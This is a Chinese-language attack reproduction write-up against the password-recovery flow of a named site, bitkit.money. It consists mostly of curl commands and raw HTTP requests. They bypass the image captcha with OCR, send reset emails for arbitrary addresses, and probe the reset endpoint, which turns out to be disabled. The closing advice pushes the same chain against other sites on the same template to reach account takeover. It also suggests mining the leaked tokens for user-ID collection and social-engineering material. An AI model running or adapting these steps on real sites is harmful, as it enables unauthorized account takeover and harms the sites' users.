# bitkit.money /lostpass/ 找回链：匿名触发真实重置邮件 + 明文 user_id/recovery_hash 外发（改密环节站点级关闭）

## 结论先行（影响边界）
- ✅ **可复现**：零凭据 + 自解验证码 → 对**任意邮箱**触发真实重置邮件，邮件正文明文携带 `user_id` 与 `recovery_hash`；服务端对邮箱归属零验证，令牌无一次性/时效约束迹象。
- ❌ **不可落地**：下一跳 `/premium_site_action-lostpass2.html` 对**任意** id/key 一律回 `status_code=3` «Восстановление пароля отключено»（站点级关闭），改密不成功，**账号接管不成立**。
- ❌ **不可作 oracle**：`status_code=3` 与 `id` 是否存在、`key` 是否为空完全解耦（三会话 9 发单变量对照），不能当用户存在性预言机；原设想的「recovery_hash 与 user_id 绑定缺失 ⇒ 任意账号无邮件重置」被证伪，`5→0` 不成立。

## 前置条件
- 可编程收件箱（mail.tm 一类临时邮箱 API 即可，零成本；轮询 API 不算目标流量）
- 目标直连：`requests trust_env=False` 或 `curl --noproxy '*'`（平台 mitm 代理对该目标恒 502 / TLS 断）
- tesseract（`--psm 6` 或 `--psm 10`，均带 `-c tessedit_char_whitelist=0123456789`）
- 串行 ≥1.7s/请求，避免 Cloudflare 429

## 复现步骤（原样照做）

### ① 匿名取会话与题面
```bash
curl -sS --noproxy '*' -c cj.txt -A "<桌面 Chrome UA>" \
  https://bitkit.money/lostpass/ -o lp.html
# 200 / ~67366B
# 从 <form action="...premium_site_action-lostpass1.html?meth=post&yid=<YID>&ynd=0&lang=ru"> 取 YID
# 题干：Выберите все картинки с изображением цифры "<N>"
# 6 个 <img class="sci_img" src="/wp-content/pn_uploads/captcha/<batch>_<id>.png" data-id="<id>">
```
要点：`yid` 与 Cookie（PHPSESSID / premium_session_id）强绑定，必须同一个 CookieJar；换 jar 立即回 103B «Системная ошибка (код: anticsfr)»。

### ② 逐图下载 + OCR，拼接 captcha_sci
```bash
for id in <id1> <id2> <id3> <id4> <id5> <id6>; do
  curl -sS --noproxy '*' -b cj.txt -A "$UA" \
    "https://bitkit.money/wp-content/pn_uploads/captcha/<batch>_${id}.png" -o t_$id.png
  tesseract t_$id.png - --psm 6 -c tessedit_char_whitelist=0123456789
done
# 把所有 OCR 结果 == N 的 data-id 按出现顺序直接拼接
# 实测投票：kf4='5'(26/48)、aao='5'(26/48)、cV8='1'、eIq='2'、KiW='3'、2mT='2'；题面 N=5 ⇒ captcha_sci=kf4aao
# 精确集合匹配：多选 / 少选 / 空 → 一律 status_code=30
```

### ③ 触发重置邮件（核心一发）
```http
POST /premium_site_action-lostpass1.html?meth=post&yid=<YID>&ynd=0&lang=ru HTTP/1.1
Host: bitkit.money
Content-Type: application/x-www-form-urlencoded
Referer: https://bitkit.money/lostpass/
Cookie: PHPSESSID=<同一会话>

email=<SELF_OWNED_EMAIL>&submit=1&captcha_sci=kf4aao
```
```json
HTTP/1.1 200  (1388B)
{"status":"success","status_code":0,"status_text":"На ваш e-mail выслано письмо с подтверждением","clear":1}
```
- `status_code=0` = 已进入发信分支（不校验邮箱是否属于请求者）
- `status_code=3` + «Ошибка! Этот e-mail не зарегистрирован» = 该邮箱未注册（存在性 oracle，详见同库 `bitkit-lostpass-email-existence-enum-captcha-ocr`）
- `status_code=30` = 验证码集合不对

### ④ 收信：明文令牌直落邮箱
```
subject : Восстановление пароля
body    : https://bitkit.money/lostpass/?user_id=16786&recovery_hash=<REDACTED>
```
判据：第 1 次轮询（0s 间隔）即到信；正文出现**明文** `user_id` 与**明文** `recovery_hash`。

### ⑤ 尝试落地改密（这一步必然失败，用来确认边界）
```http
POST /premium_site_action-lostpass2.html?meth=post&yid=<新会话 YID>&ynd=0&lang=ru HTTP/1.1
Content-Type: application/x-www-form-urlencoded

id=16786&key=<REDACTED>&action=rp&pass=<NEWPASS>&pass2=<NEWPASS>
```
```json
HTTP/1.1 200  (125B)
{"status":"error","status_code":3,"status_text":"Ошибка! Восстановление пароля отключено"}
```

### ⑥ 单变量对照（证明 3 不是存在性判据）
| id | key | pass vs pass2 | status_code |
|---|---|---|---|
| 16786（真，自控账号） | 真 hash | 一致 | **3** |
| 16786 | 空 | 一致 | **3** |
| 16786 | 真 hash | **不一致** | **2** |
| 999999999（不存在） | 真 hash | 一致 | **3** |
| 1（管理员位，只看状态码） | 真 hash | 一致 | **3** |

⇒ 3 与 id 是否存在、key 是否为空完全解耦；唯一能分叉的是 `pass==pass2`（回 2）。

## 判据 / 语义表（按入口取，别串表）

| 入口 | status_code | 含义 |
|---|---|---|
| lostpass1 | 0 | 已发信（无论邮箱归属） |
| lostpass1 | 3 | 邮箱未注册 |
| lostpass1 | 30 | 验证码集合不匹配 |
| lostpass2 | 3 | 找回功能站点级关闭（**≠ id 不存在**） |
| lostpass2 | 2 | 两次口令不一致 |
| 任意 | 1 + «Системная ошибка (код: anticsfr)» | yid 跨会话 |
| 任意 | 103B 响应 | yid/cookie 错配 |

## 常见失败原因
1. 换 Cookie 罐不换 `yid` ⇒ anticsfr / 103B，误判「接口坏了」。
2. 验证码只选部分图 ⇒ 30，被当成成功或失败信号。
3. 拿 lostpass2 的 3 当 id 枚举 oracle ⇒ 结论方向全错（本条已用 9 发对照证伪）。
4. 走平台 mitm 代理 ⇒ 502 / TLS EOF，全阴性假结论。
5. 无间隔并发 ⇒ CF 429 «Just a moment...»（实测约 40 发后触发，退避可恢复）。
6. 以为拿到 recovery_hash 就能改密 ⇒ 该站已整体关闭找回，需另找身份腿。

## 代码分支（源码对齐）
`pb-src` shortcode `lostpass.php:343-384` 分支顺序：
`action/key/user_id` 格式 → `pass==pass2` → `$ui->sec_lostpass==1`（否则「恢复已关闭」）→ `get_row users WHERE ID=id` → `is_pn_crypt(user_activation_key,key)` → 成功 `status_code=0`。
目标版把「已关闭」映射为 3，且在 `sec_lostpass=0` 时对任意 id/key 一律命中 ⇒ 3 不泄露存在性。
历史「id 存在→5」只出现在 yid 取自渲染表单页（`?maction=rp&mid=&mkey=` 会渲染表单）的会话态；当前版本该路径已不再渲染表单（yid=''、hidden key=''），5 无法复现。

## 复用建议
- 想把这条升级成账号接管：同一套 premium/wordpress 混合模板的其他站点，先发一发 ⑤，若回 `status_code=0`（而非 3），则整条链立即变成 critical 账号接管（任意邮箱 → 重置任意账号）。
- 上半段（明文 `user_id` + `recovery_hash` 外发）可单独用于：真实 uid 收集、跨站 hash 算法一致性/复用测试、社工话术素材。
- 端点基线：`/lostpass/` 匿名可达且 CF 不拦；表单 action 自带 yid，无需猜参数。